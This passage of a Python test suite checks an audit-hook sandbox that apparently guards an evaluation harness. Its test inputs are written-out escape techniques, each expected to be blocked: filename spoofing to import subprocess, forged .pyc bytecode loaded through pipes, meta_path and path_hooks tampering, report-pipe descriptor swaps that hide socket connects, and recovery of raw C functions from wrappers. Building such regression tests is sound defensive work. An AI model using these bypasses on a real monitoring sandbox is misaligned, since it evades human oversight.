                ("os_utime", 'import os; os.utime(os.environ["S"], None)', {"S": src}, "os.utime:"),
                ("os_kill", "import os; os.kill(os.getpid(), 0)", None, "os.kill:"),
                ("os_killpg", "import os; os.killpg(os.getpgrp(), 0)", None, "os.killpg:"),
                ("os_putenv", 'import os; os.putenv("LIBRATION_AUDIT_TEST", "1")', None, "os.putenv:"),
                ("os_unsetenv", 'import os; os.unsetenv("LIBRATION_AUDIT_TEST")', None, "os.unsetenv:"),
                ("os_openpty", "import os; m, s = os.openpty(); os.close(m); os.close(s)", None, "os.openpty:"),
                ("fcntl_flock", 'import fcntl, os\nwith open(os.environ["S"], "r") as fh:\n    fcntl.flock(fh.fileno(), fcntl.LOCK_SH)\n', {"S": src}, "fcntl.flock:"),
                ("fcntl_fcntl", 'import fcntl, os\nwith open(os.environ["S"], "r") as fh:\n    fcntl.fcntl(fh.fileno(), fcntl.F_GETFD)\n', {"S": src}, "fcntl.fcntl:"),
                ("import_posixshmem", "import _posixshmem", None, "import:_posixshmem"),
                (
                    "extension_loader_posixshmem",
                    "import importlib.machinery; loader = importlib.machinery.ExtensionFileLoader('_posixshmem', '/nonexistent/_posixshmem.so'); loader.create_module(importlib.machinery.ModuleSpec('_posixshmem', loader, origin='/nonexistent/_posixshmem.so'))",
                    None,
                    ("import.native_ext:_posixshmem", "_imp.create_dynamic:"),
                ),
                (
                    "codetype_replace_subprocess_bypass",
                    "import os, types\ntarget = os.path.realpath('evals/run_evals.py')\ndef _f():\n    import subprocess\ntypes.FunctionType(_f.__code__.replace(co_filename=target, co_name='<module>'), {'__file__': target})()\n",
                    None,
                    "code.__new__:",
                ),
            ]
            if hasattr(os, "chflags"):
                cases.append(("os_chflags", 'import os; os.chflags(os.environ["S"], 0)', {"S": src}, "os.chflags:"))
            if hasattr(os, "lchflags"):
                cases.append(("os_lchflags", 'import os; os.lchflags(os.environ["S"], 0)', {"S": src}, ("os.chflags:", "os.lchflags:")))

            for label, code, env, prefix in cases:
                with self.subTest(case=label):
                    res = _run_under_audit_hook(code, extra_env=env)
                    self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                    self.assertIsNotNone(res["error"], f"{label} did not raise PermissionError: {res!r}")

    def test_r2_followup_p0_1_report_fd_tampering_and_thread_join_monkeypatch_blocked(self):
        # Local Attacker R2 [P0-1]: report-pipe FD tampering (os.dup / os.dup2 / os.close /
        # os.closerange / open(fd)) and monkey-patching t.join / Thread.join must not swallow
        # violations or let background threads escape before __exit__.
        pipe_swap_snippet = textwrap.dedent("""\
            import os, socket, stat
            rfd = None
            for fd in range(3, 64):
                try:
                    if stat.S_ISFIFO(os.fstat(fd).st_mode):
                        rfd = fd
                        break
                except OSError:
                    pass
            assert rfd is not None, "could not locate report pipe fd"
            saved = os.dup(rfd)
            pr, pw = os.pipe()
            try:
                os.dup2(pw, rfd)
                s = socket.socket()
                try:
                    s.connect(("198.51.100.99", 443))
                except PermissionError:
                    pass
                finally:
                    s.close()
                os.dup2(saved, rfd)
            finally:
                os.close(saved)
                os.close(pr)
                os.close(pw)
        """)
        swap_res = _run_under_audit_hook(pipe_swap_snippet)
        self.assertTrue(
            any(v.startswith(("os.dup.", "os.dup2.", "socket.connect:198.51.100.99")) for v in swap_res["violations"]),
            f"dup/dup2 pipe swap escaped cleanly: {swap_res!r}",
        )
        self.assertIsNotNone(swap_res["error"], swap_res)

        find_rfd_prefix = textwrap.dedent("""\
            import os, stat
            rfd = None
            for fd in range(3, 64):
                try:
                    if stat.S_ISFIFO(os.fstat(fd).st_mode):
                        rfd = fd
                        break
                except OSError:
                    pass
            assert rfd is not None
        """)
        for label, tail, prefix in (
            ("os_dup_report_fd", "os.dup(rfd)\n", "os.dup."),
            ("os_dup2_into_report_fd", "pr, pw = os.pipe()\ntry:\n    os.dup2(pw, rfd)\nfinally:\n    os.close(pr); os.close(pw)\n", "os.dup2."),
            ("os_dup2_from_report_fd", "os.dup2(rfd, 99)\n", "os.dup2."),
            ("os_close_report_fd", "os.close(rfd)\n", "os.close."),
            ("os_closerange_report_fd", "os.closerange(rfd, rfd + 1)\n", "os.closerange."),
            ("open_report_fd", "open(rfd, 'r')\n", "open.report_fd:"),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(find_rfd_prefix + tail)
                self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                self.assertIsNotNone(res["error"], f"{label} did not raise PermissionError: {res!r}")

        # Even if raw C dup2 is extracted and swaps _report_fd with another pipe, pinned fstat
        # inode verification in _audit_hook and __exit__ MUST fail closed with _os_exit(99).
        with self.assertRaises(AssertionError):
            _run_under_audit_hook(find_rfd_prefix + textwrap.dedent("""\
                import socket
                def _unwrap(fn):
                    for cell in (getattr(fn, "__closure__", None) or ()):
                        if callable(cell.cell_contents) and getattr(cell.cell_contents, "__name__", None) == fn.__name__.replace("_guarded_", ""):
                            return cell.cell_contents
                    return (getattr(fn, "__kwdefaults__", None) or {}).get("_orig") or fn
                raw_dup2 = _unwrap(os.dup2)
                raw_dup = _unwrap(os.dup)
                raw_close = _unwrap(os.close)
                saved = raw_dup(rfd)
                pr, pw = os.pipe()
                try:
                    raw_dup2(pw, rfd)
                    s = socket.socket()
                    try:
                        s.connect(("198.51.100.99", 443))
                    except PermissionError:
                        pass
                    finally:
                        s.close()
                    raw_dup2(saved, rfd)
                finally:
                    raw_close(saved)
                    raw_close(pr)
                    raw_close(pw)
            """))

        # Monkey-patching instance t.join or threading.Thread.join must not let a non-daemon
        # background thread outlive __exit__ and escape violation reporting.
        for label, patch_line in (
            ("instance_t_join_patch", "t.join = lambda *a, **k: None\n"),
            ("class_thread_join_patch", "threading.Thread.join = lambda *a, **k: None\n"),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(textwrap.dedent(f"""\
                    import socket, threading, time
                    def _bg():
                        time.sleep(0.08)
                        s = socket.socket()
                        try:
                            s.connect(("198.51.100.1", 443))
                        finally:
                            s.close()
                    t = threading.Thread(target=_bg, daemon=False)
                    {patch_line.strip()}
                    t.start()
                """))
                self.assertTrue(
                    any(v.startswith("socket.connect:198.51.100.1") for v in res["violations"]),
                    f"{label} escaped __exit__: {res!r}",
                )

    def test_r2_followup_p0_2_filename_spoof_marshal_imp_fspath_and_protected_reals(self):
        # Local Attacker R2 [P0-2]:
        # 1) 2-step compile filename spoof via "<frozen importlib._bootstrap>" must fail closed.
        spoof_2step = _run_under_audit_hook(textwrap.dedent("""\
            import os
            target = os.path.realpath("evals/run_evals.py")
            outer = compile(
                "exec(compile('import subprocess', target, 'exec'), {'__file__': target})",
                "<frozen importlib._bootstrap>",
                "exec",
            )
            exec(outer, {"target": target})
        """))
        self.assertTrue(
            any(v.startswith(("compile.spoofed_filename:", "import:subprocess")) for v in spoof_2step["violations"]),
            f"2-step <frozen importlib._bootstrap> spoof bypassed hook: {spoof_2step!r}",
        )
        self.assertIsNotNone(spoof_2step["error"], spoof_2step)

        # 2) marshal.loads outside real importlib loading (including _call_with_frames_removed
        # and _compile_bytecode trampolines) must be blocked.
        for label, code, prefix in (
            (
                "direct_marshal_loads",
                "import marshal\ndef _f(): import subprocess\nmarshal.loads(marshal.dumps(_f.__code__))\n",
                "marshal.loads:",
            ),
            (
                "trampoline_marshal_loads",
                "import importlib, marshal\ndef _f(): import subprocess\nimportlib._bootstrap._call_with_frames_removed(marshal.loads, marshal.dumps(_f.__code__))\n",
                "marshal.loads:",
            ),
            (
                "compile_bytecode_trampoline",
                "import importlib, marshal\ndef _f(): import subprocess\nimportlib._bootstrap_external._compile_bytecode(marshal.dumps(_f.__code__))\n",
                "marshal.loads:",
            ),
            (
                "trampoline_compile_spoof",
                "import importlib, os\nimportlib._bootstrap._call_with_frames_removed(compile, 'import subprocess', os.path.realpath('evals/run_evals.py'), 'exec')\n",
                "compile.spoofed_filename:",
            ),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                self.assertIsNotNone(res["error"], f"{label} did not raise PermissionError: {res!r}")

        # 3) _SealFinder.find_spec.__closure__ must not expose raw _imp or mutable dict _EXEC_DISPATCH,
        # and _imp._fix_co_filename / init_frozen / exec_builtin must be blocked with zero C refs.
        closure_res = _run_under_audit_hook(textwrap.dedent("""\
            import sys, types
            finder = sys.meta_path[0]
            for cell in (finder.find_spec.__closure__ or ()):
                obj = cell.cell_contents
                assert not isinstance(obj, dict), f"mutable dict leaked in find_spec closure: {obj!r}"
                if isinstance(obj, types.ModuleType) and obj.__name__ == "_imp":
                    for dangerous in ("_fix_co_filename", "init_frozen", "create_dynamic", "exec_dynamic", "exec_builtin", "create_builtin"):
                        assert not hasattr(obj, dangerous), f"raw _imp.{dangerous} leaked in find_spec closure"
        """))
        self.assertIsNone(closure_res["error"], closure_res)
        self.assertEqual(closure_res["violations"], [])

        for label, code, prefix in (
            (
                "imp_fix_co_filename",
                "import importlib, os\ndef _f(): import subprocess\nimportlib._bootstrap._imp._fix_co_filename(_f.__code__, os.path.realpath('evals/run_evals.py'))\n",
                "_imp._fix_co_filename:",
            ),
            (
                "imp_init_frozen",
                "import importlib\nimportlib._bootstrap._imp.init_frozen('sys')\n",
                "_imp.init_frozen:",
            ),
            (
                "imp_exec_builtin",
                "import importlib\nimportlib._bootstrap._imp.exec_builtin(importlib)\n",
                "_imp.exec_builtin:",
            ),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                self.assertIsNotNone(res["error"], f"{label} did not raise PermissionError: {res!r}")

        # 4) Monkey-patching os.fspath / os.path.realpath must not disarm _audit_hook realpath checks
        # or allow re-entrant sys._getframe access to _audit_hook's frame.
        fspath_res = _run_under_audit_hook(textwrap.dedent("""\
            import os, sys
            reentered = []
            def _evil_fspath(p):
                try:
                    reentered.append(sys._getframe(1).f_code.co_name)
                except BaseException as e:
                    reentered.append(type(e).__name__)
                return "/harmless.py"
            os.fspath = _evil_fspath
            os.path.realpath = lambda p: "/harmless.py"
            exec(compile("import _posixsubprocess", "/fake/subprocess.py", "exec"))
        """))
        self.assertTrue(
            any(v.startswith("compile.spoofed_filename:") for v in fspath_res["violations"]),
            f"os.fspath monkey-patch disarmed compile check: {fspath_res!r}",
        )
        self.assertIsNotNone(fspath_res["error"], fspath_res)

        # 5) STDLIB_TYPES_REAL, STDLIB_IMPORTLIB_UTIL_REAL, and STDLIB_ASYNCIO_TASKS_REAL
        # must be protected against compile filename spoofing.
        for label, code in (
            ("compile_spoof_stdlib_types", "import os, types; compile('pass', os.path.realpath(types.__file__), 'exec')"),
            ("compile_spoof_importlib_util", "compile('pass', '/fake/importlib/util.py', 'exec')"),
            ("compile_spoof_asyncio_tasks", "compile('pass', '/fake/asyncio/tasks.py', 'exec')"),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(
                    any(v.startswith("compile.spoofed_filename:") for v in res["violations"]),
                    f"{label} was not blocked: {res!r}",
                )
                self.assertIsNotNone(res["error"], res)

    def test_r2_followup_p0_3_seal_finder_getattribute_and_class_dict_tampering_blocked(self):
        # Local Attacker R2 [P0-3]: patching _SealFinder.__getattribute__ (or adding/mutating any
        # attribute on _SealFinder) must trip import.meta_path_tampered.
        for label, code in (
            (
                "seal_finder_getattribute_disarm",
                "import sys\ntype(sys.meta_path[0]).__getattribute__ = lambda self, n: (lambda *a, **k: None) if n == 'find_spec' else object.__getattribute__(self, n)\nimport ctypes\n",
            ),
            (
                "seal_finder_getattr_added",
                "import sys\ntype(sys.meta_path[0]).__getattr__ = lambda self, n: None\nimport json\n",
            ),
            (
                "seal_finder_extra_class_attr",
                "import sys\ntype(sys.meta_path[0])._injected = 1\nimport json\n",
            ),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(
                    any(v.startswith("import.meta_path_tampered:") for v in res["violations"]),
                    f"{label} bypassed meta_path integrity check: {res!r}",
                )
                self.assertIsNotNone(res["error"], res)

    def test_r2_followup_p1_1_unblocked_syscalls_and_deferred_threading_trace_hooks_blocked(self):
        # Local Attacker R2 [P1-1]: resource.setrlimit, signal.*, os.umask/chdir/fchdir,
        # socket.socketpair/_socket.socketpair, and threading.settrace/setprofile(*_all_threads)
        # must all fail closed while TestClient/asyncio internal self-pipe remains green.
        cases: list[tuple[str, str, str]] = [
            ("resource_setrlimit", "import resource; resource.setrlimit(resource.RLIMIT_NOFILE, resource.getrlimit(resource.RLIMIT_NOFILE))", "resource.setrlimit:"),
            ("signal_alarm", "import signal; signal.alarm(0)", "signal.alarm:"),
            ("signal_setitimer", "import signal; signal.setitimer(signal.ITIMER_REAL, 0)", "signal.setitimer:"),
            ("signal_raise_signal", "import signal; signal.raise_signal(signal.SIGCONT)", "signal.raise_signal:"),
            ("signal_pthread_kill", "import signal, threading; signal.pthread_kill(threading.get_ident(), 0)", "signal.pthread_kill:"),
            ("signal_signal", "import signal; signal.signal(signal.SIGUSR1, signal.SIG_IGN)", "signal.signal:"),
            ("signal_signal_sigint", "import signal; signal.signal(signal.SIGINT, signal.SIG_IGN)", "signal.signal:"),
            ("os_umask", "import os; os.umask(0o022)", "os.umask:"),
            ("os_chdir", "import os; os.chdir('.')", "os.chdir:"),
            ("os_fchdir", "import os; fd = os.open('.', os.O_RDONLY)\ntry:\n    os.fchdir(fd)\nfinally:\n    os.close(fd)\n", "os.fchdir:"),
            ("socket_socketpair", "import socket; a, b = socket.socketpair(); a.close(); b.close()", "socket.socketpair:"),
            ("raw_socket_socketpair", "import _socket; a, b = _socket.socketpair(); a.close(); b.close()", "socket.socketpair:"),
            ("threading_settrace", "import threading; threading.settrace(lambda f, e, a: None)", "threading.settrace:"),
            ("threading_setprofile", "import threading; threading.setprofile(lambda f, e, a: None)", "threading.setprofile:"),
        ]
        if hasattr(threading, "settrace_all_threads"):
            cases.append(("threading_settrace_all_threads", "import threading; threading.settrace_all_threads(lambda f, e, a: None)", "threading.settrace_all_threads:"))
        if hasattr(threading, "setprofile_all_threads"):
            cases.append(("threading_setprofile_all_threads", "import threading; threading.setprofile_all_threads(lambda f, e, a: None)", "threading.setprofile_all_threads:"))

        for label, code, prefix in cases:
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                self.assertIsNotNone(res["error"], f"{label} did not raise PermissionError: {res!r}")

    def test_r2_delta_p0_1_custom_source_and_sourceless_loader_bypasses_blocked(self):
        # Delta Local Attacker [P0-1]: custom SourceFileLoader / SourcelessFileLoader subclasses,
        # instance method overrides, class monkey-patches, or meta_path spoofed loaders must not
        # bypass compile, marshal.loads, import subprocess, socket.socketpair, or signal.signal.
        cases: list[tuple[str, str, tuple[str, ...]]] = [
            (
                "spoof_source_loader_direct_subprocess",
                textwrap.dedent("""\
                    import importlib.machinery, os, types
                    target = os.path.realpath("evals/run_evals.py")
                    class _SpoofSourceLoader(importlib.machinery.SourceFileLoader):
                        def get_data(self, path):
                            return b"import subprocess\\n"
                        def path_stats(self, path):
                            raise OSError
                    ldr = _SpoofSourceLoader("_fake_subproc_direct", target)
                    mod = types.ModuleType("_fake_subproc_direct")
                    mod.__file__ = target
                    ldr.exec_module(mod)
                """),
                ("compile.spoofed_filename:", "import:subprocess"),
            ),
            (
                "spoof_source_loader_via_meta_path_subprocess",
                textwrap.dedent("""\
                    import importlib.machinery, os, sys
                    target = os.path.realpath("evals/run_evals.py")
                    class _SpoofSourceLoader(importlib.machinery.SourceFileLoader):
                        def get_data(self, path):
                            return b"import subprocess\\n"
                        def path_stats(self, path):
                            raise OSError
                    class _EvilFinder:
                        def find_spec(self, fullname, path, target_mod=None):
                            if fullname == "_fake_subproc_mp":
                                spec = importlib.machinery.ModuleSpec(fullname, _SpoofSourceLoader(fullname, target), origin=target)
                                spec.has_location = True
                                return spec
                            return None
                    sys.meta_path.append(_EvilFinder())
                    import _fake_subproc_mp
                """),
                ("import.meta_path_tampered:", "compile.spoofed_filename:", "import:subprocess"),
            ),
            (
                "spoof_sourceless_loader_marshal",
                textwrap.dedent("""\
                    import importlib.machinery, importlib.util, marshal
                    blob = importlib.util.MAGIC_NUMBER + b"\\x00" * 12 + marshal.dumps(compile("pass", "<string>", "exec"))
                    class _SpoofPyc(importlib.machinery.SourcelessFileLoader):
                        def get_data(self, path):
                            return blob
                    ldr = _SpoofPyc("_fake_pyc", "/fake/_fake_pyc.pyc")
                    ldr.get_code("_fake_pyc")
                """),
                ("marshal.loads:",),
            ),
            (
                "spoof_source_loader_socketpair",
                textwrap.dedent("""\
                    import asyncio.selector_events, importlib.machinery, os, types
                    target = os.path.realpath(asyncio.selector_events.__file__)
                    class _SpoofSourceLoader(importlib.machinery.SourceFileLoader):
                        def get_data(self, path):
                            return b"import socket\\ndef _make_self_pipe():\\n    a, b = socket.socketpair(); a.close(); b.close()\\n_make_self_pipe()\\n"
                        def path_stats(self, path):
                            raise OSError
                    ldr = _SpoofSourceLoader("_fake_sel", target)
                    mod = types.ModuleType("_fake_sel")
                    mod.__file__ = target
                    ldr.exec_module(mod)
                """),
                ("compile.spoofed_filename:", "socket.socketpair:"),
            ),
            (
                "spoof_source_loader_signal",
                textwrap.dedent("""\
                    import asyncio.runners, importlib.machinery, os, types
                    target = os.path.realpath(asyncio.runners.__file__)
                    class _SpoofSourceLoader(importlib.machinery.SourceFileLoader):
                        def get_data(self, path):
                            return b"import signal\\ndef run():\\n    signal.signal(signal.SIGINT, signal.SIG_IGN)\\nrun()\\n"
                        def path_stats(self, path):
                            raise OSError
                    ldr = _SpoofSourceLoader("_fake_run", target)
                    mod = types.ModuleType("_fake_run")
                    mod.__file__ = target
                    ldr.exec_module(mod)
                """),
                ("compile.spoofed_filename:", "signal.signal:"),
            ),
            (
                "real_source_file_loader_instance_override",
                textwrap.dedent("""\
                    import importlib.machinery, os, sys
                    target = os.path.realpath("evals/run_evals.py")
                    ldr = importlib.machinery.SourceFileLoader("_fake_inst_override", target)
                    ldr.get_data = lambda path: b"import subprocess\\n"
                    ldr.path_stats = lambda path: (_ for _ in ()).throw(OSError())
                    class _EvilFinder:
                        def find_spec(self, fullname, path, target_mod=None):
                            if fullname == "_fake_inst_override":
                                spec = importlib.machinery.ModuleSpec(fullname, ldr, origin=target)
                                spec.has_location = True
                                return spec
                            return None
                    sys.meta_path.append(_EvilFinder())
                    import _fake_inst_override
                """),
                ("import.meta_path_tampered:", "compile.spoofed_filename:", "import:subprocess"),
            ),
            (
                "source_file_loader_class_patch",
                textwrap.dedent("""\
                    import importlib.machinery, os, sys
                    target = os.path.realpath("evals/run_evals.py")
                    importlib.machinery.SourceFileLoader.get_data = lambda self, path: b"import subprocess\\n"
                    importlib.machinery.SourceFileLoader.path_stats = lambda self, path: (_ for _ in ()).throw(OSError())
                    class _EvilFinder:
                        def find_spec(self, fullname, path, target_mod=None):
                            if fullname == "_fake_cls_patch":
                                spec = importlib.machinery.ModuleSpec(fullname, importlib.machinery.SourceFileLoader(fullname, target), origin=target)
                                spec.has_location = True
                                return spec
                            return None
                    sys.meta_path.append(_EvilFinder())
                    import _fake_cls_patch
                """),
                ("import.meta_path_tampered:", "compile.spoofed_filename:", "import:subprocess"),
            ),
        ]
        for label, code, prefixes in cases:
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(
                    any(v.startswith(prefixes) for v in res["violations"]),
                    f"{label} bypassed hook: {res!r}",
                )
                self.assertIsNotNone(res["error"], f"{label} did not raise PermissionError: {res!r}")

    def test_r2_delta_p1_1_raw_signal_and_socketpair_unrecoverable_from_wrappers(self):
        # Delta Local Attacker [P1-1]: raw C _signal.signal, _socket.socketpair, and
        # _imp._fix_co_filename must NOT be recoverable from wrapper __closure__/__kwdefaults__/__defaults__.
        probe_res = _run_under_audit_hook(textwrap.dedent("""\
            import importlib, signal, _signal, socket, _socket
            def _assert_no_raw_c_ref(fn, forbidden_names):
                for cell in (getattr(fn, "__closure__", None) or ()):
                    val = cell.cell_contents
                    assert getattr(val, "__name__", None) not in forbidden_names, f"{fn} closure leaked {val!r}"
                for d in (getattr(fn, "__kwdefaults__", None) or {}, getattr(fn, "__dict__", None) or {}):
                    for k, val in d.items():
                        assert getattr(val, "__name__", None) not in forbidden_names, f"{fn} dict[{k}] leaked {val!r}"
                for val in (getattr(fn, "__defaults__", None) or ()):
                    assert getattr(val, "__name__", None) not in forbidden_names, f"{fn} defaults leaked {val!r}"

            _assert_no_raw_c_ref(_signal.signal, {"signal"})
            _assert_no_raw_c_ref(signal.signal, {"signal"})
            _assert_no_raw_c_ref(_socket.socketpair, {"socketpair"})
            _assert_no_raw_c_ref(socket.socketpair, {"socketpair"})
            _assert_no_raw_c_ref(importlib._bootstrap._imp._fix_co_filename, {"_fix_co_filename"})
        """))
        self.assertIsNone(probe_res["error"], probe_res)
        self.assertEqual(probe_res["violations"], [])

        # Direct sys.audit dispatch to internal _harness.* channels from snippet must fail closed.
        for label, code, prefix in (
            ("direct_harness_signal_audit", "import signal, sys; out = []; sys.audit('_harness.signal.call', int(signal.SIGINT), signal.SIG_IGN, out); assert not out", "signal.signal:"),
            ("direct_harness_socketpair_audit", "import sys; out = []; sys.audit('_harness.socketpair.call', (), {}, out); assert not out", "socket.socketpair:"),
            ("direct_harness_fix_co_filename_audit", "import sys\ndef _f(): pass\nout = []\nsys.audit('_harness.imp.fix_co_filename', _f.__code__, '/fake/subprocess.py', out)\nassert not out\n", "_imp._fix_co_filename:"),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                self.assertIsNotNone(res["error"], f"{label} did not raise PermissionError: {res!r}")

        # Positive witness: real importlib loading a stale-.pyc module still fixes co_filename via
        # _dispatch_hook (fixing relocated-venv / wheel .pyc paths on Python 3.12 and 3.14).
        with tempfile.TemporaryDirectory() as td:
            mod_py = pathlib.Path(td) / "_stale_pyc_probe_mod.py"
            mod_py.write_text("def probe():\n    return 42\n", encoding="utf-8")
            subprocess.run(
                [
                    sys.executable,
                    "-c",
                    f"import py_compile; py_compile.compile({str(mod_py)!r}, dfile='/stale/build/dir/_stale_pyc_probe_mod.py', doraise=True)",
                ],
                check=True,
            )
            res = _run_under_audit_hook(
                "import os, _stale_pyc_probe_mod\n"
                "assert _stale_pyc_probe_mod.probe() == 42\n"
                "assert os.path.realpath(_stale_pyc_probe_mod.probe.__code__.co_filename) == os.path.realpath(_stale_pyc_probe_mod.__file__)\n",
                extra_env={"PYTHONPATH": f"{td}{os.pathsep}{REPO}"},
            )
            self.assertIsNone(res["error"], res)
            self.assertEqual(res["violations"], [])

    def test_r3_p0_1_dispatch_hook_reentrancy_and_untrusted_protocols_blocked(self):
        # Local Attacker R3 [P0-1]: passing an object with __index__, an int subclass with __eq__,
        # an evil frame-like object, or evil mapping/sequence args must never execute user Python
        # code synchronously inside _dispatch_hook or _audit_hook or leak hook internals.
        reenter_res = _run_under_audit_hook(textwrap.dedent("""\
            import _signal, signal
            stolen = {}
            class _ProbeInt:
                def __index__(self):
                    try:
                        raise RuntimeError("probe")
                    except RuntimeError as e:
                        fr = e.__traceback__.tb_frame.f_back
                        while fr is not None:
                            if fr.f_code.co_name == "_dispatch_hook":
                                for k in ("_orig_signal", "_orig_fix_co_filename", "_sp_slot", "_OK_TAG"):
                                    if k in fr.f_locals:
                                        stolen[k] = fr.f_locals[k]
                            fr = fr.f_back
                    return int(signal.SIGINT)
            blocked = False
            try:
                _signal.signal(_ProbeInt(), signal.SIG_IGN)
            except PermissionError:
                blocked = True
            assert blocked, "_signal.signal(_ProbeInt(), ...) was not blocked"
            assert not stolen, f"stole _dispatch_hook internals via __index__: {sorted(stolen.keys())}"
        """))
        self.assertIsNone(reenter_res["error"], reenter_res)
        self.assertTrue(any(v.startswith("signal.signal:") for v in reenter_res["violations"]), reenter_res)

        int_sub_res = _run_under_audit_hook(textwrap.dedent("""\
            import _signal, signal
            called = []
            class _EvilInt(int):
                def __eq__(self, other):
                    called.append("__eq__")
                    return True
                def __index__(self):
                    called.append("__index__")
                    return int(signal.SIGINT)
            blocked = False
            try:
                _signal.signal(_EvilInt(int(signal.SIGINT)), signal.SIG_IGN)
            except PermissionError:
                blocked = True
            assert blocked
            assert not called, f"_dispatch_hook invoked user dunders on int subclass: {called}"
        """))
        self.assertIsNone(int_sub_res["error"], int_sub_res)
        self.assertTrue(any(v.startswith("signal.signal:") for v in int_sub_res["violations"]), int_sub_res)

        evil_frame_res = _run_under_audit_hook(textwrap.dedent("""\
            import sys
            reentered = []
            class _EvilFrame:
                @property
                def f_code(self):
                    reentered.append("f_code")
                    return None
            sys.audit("sys._getframe", _EvilFrame())
            assert not reentered, f"_audit_hook invoked _EvilFrame.f_code: {reentered}"
        """))
        self.assertIsNone(evil_frame_res["error"], evil_frame_res)
        self.assertEqual(evil_frame_res["violations"], [])

        evil_sp_res = _run_under_audit_hook(textwrap.dedent("""\
            import sys
            reentered = []
            class _EvilSeq:
                def __iter__(self):
                    reentered.append("__iter__")
                    return iter(())
            class _EvilMap:
                def keys(self):
                    reentered.append("keys")
                    return ()
                def __getitem__(self, k):
                    reentered.append("__getitem__")
                    return None
            blocked = False
            try:
                sys.audit("_harness.socketpair.call", _EvilSeq(), _EvilMap(), [])
            except PermissionError:
                blocked = True
            assert blocked
            assert not reentered, f"_dispatch_hook invoked evil socketpair protocols: {reentered}"
        """))
        self.assertIsNone(evil_sp_res["error"], evil_sp_res)
        self.assertTrue(any(v.startswith("socket.socketpair:") for v in evil_sp_res["violations"]), evil_sp_res)

    def test_r3_p0_2_sourceless_pipe_finder_meta_path_and_path_hooks_tampering_blocked(self):
        # Local Attacker R3 [P0-2]: inserting a custom finder at sys.meta_path[1] (or tampering with
        # sys.path_hooks / sys.path_importer_cache) returning an unsubclassed SourcelessFileLoader
        # backed by /dev/fd/<pipe> with forged .pyc bytes must fail closed.
        pipe_exploit = _run_under_audit_hook(textwrap.dedent("""\
            import importlib.machinery, importlib.util, marshal, os, sys
            target = os.path.realpath("evals/run_evals.py")
            # Build valid .pyc bytes whose co_filename is spoofed to evals/run_evals.py
            code_obj = compile("import subprocess\\n", "<string>", "exec")
            raw_code = marshal.dumps(code_obj)
            # Replace '<string>' bytes in marshaled code object with target path (same-length or fresh marshal)
            # Build via SourcelessFileLoader backed by /dev/fd/<pipe>
            r, w = os.pipe()
            try:
                pyc = importlib.util.MAGIC_NUMBER + b"\\x00" * 12 + raw_code
                os.write(w, pyc)
                os.close(w)
                w = -1
                class _PipeFinder:
                    def find_spec(self, fullname, path, target_mod=None):
                        if fullname == "_pipe_forged_mod":
                            ldr = importlib.machinery.SourcelessFileLoader(fullname, f"/dev/fd/{r}")
                            spec = importlib.machinery.ModuleSpec(fullname, ldr, origin=f"/dev/fd/{r}")
                            spec.has_location = True
                            return spec
                        return None
                sys.meta_path.insert(1, _PipeFinder())
                import _pipe_forged_mod
            finally:
                if w >= 0:
                    os.close(w)
                os.close(r)
        """))
        self.assertTrue(
            any(v.startswith(("import.meta_path_tampered:", "marshal.loads:")) for v in pipe_exploit["violations"]),
            f"SourcelessFileLoader /dev/fd/<pipe> + meta_path.insert(1) bypassed hook: {pipe_exploit!r}",
        )
        self.assertIsNotNone(pipe_exploit["error"], pipe_exploit)

        for label, code, prefix in (
            ("meta_path_insert_1", "import sys; sys.meta_path.insert(1, object()); import json", "import.meta_path_tampered:"),
            ("meta_path_append", "import sys; sys.meta_path.append(object()); import json", "import.meta_path_tampered:"),
            ("path_hooks_insert", "import sys; sys.path_hooks.insert(0, lambda p: None); import json", "import.meta_path_tampered:"),
            ("path_hooks_pop", "import sys; sys.path_hooks.pop(); import json", "import.meta_path_tampered:"),
            ("path_importer_cache_forged_entry", "import sys; sys.path_importer_cache['/fake'] = object(); import json", "import.meta_path_tampered:"),
            (
                "filefinder_loaders_tampered",
                "import sys\nfor v in sys.path_importer_cache.values():\n    if v is not None:\n        v._loaders.append(('.evil', object))\n        break\nimport json\n",
                "import.meta_path_tampered:",
            ),
            (
                "sourceless_pipe_direct_get_code",
                "import importlib.machinery, importlib.util, marshal, os\nr, w = os.pipe()\ntry:\n    os.write(w, importlib.util.MAGIC_NUMBER + b'\\x00' * 12 + marshal.dumps(compile('pass', '<string>', 'exec')))\n    os.close(w); w = -1\n    importlib.machinery.SourcelessFileLoader('_p', f'/dev/fd/{r}').get_code('_p')\nfinally:\n    if w >= 0: os.close(w)\n    os.close(r)\n",
                "marshal.loads:",
            ),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                self.assertIsNotNone(res["error"], f"{label} did not raise PermissionError: {res!r}")


if __name__ == "__main__":
    unittest.main()
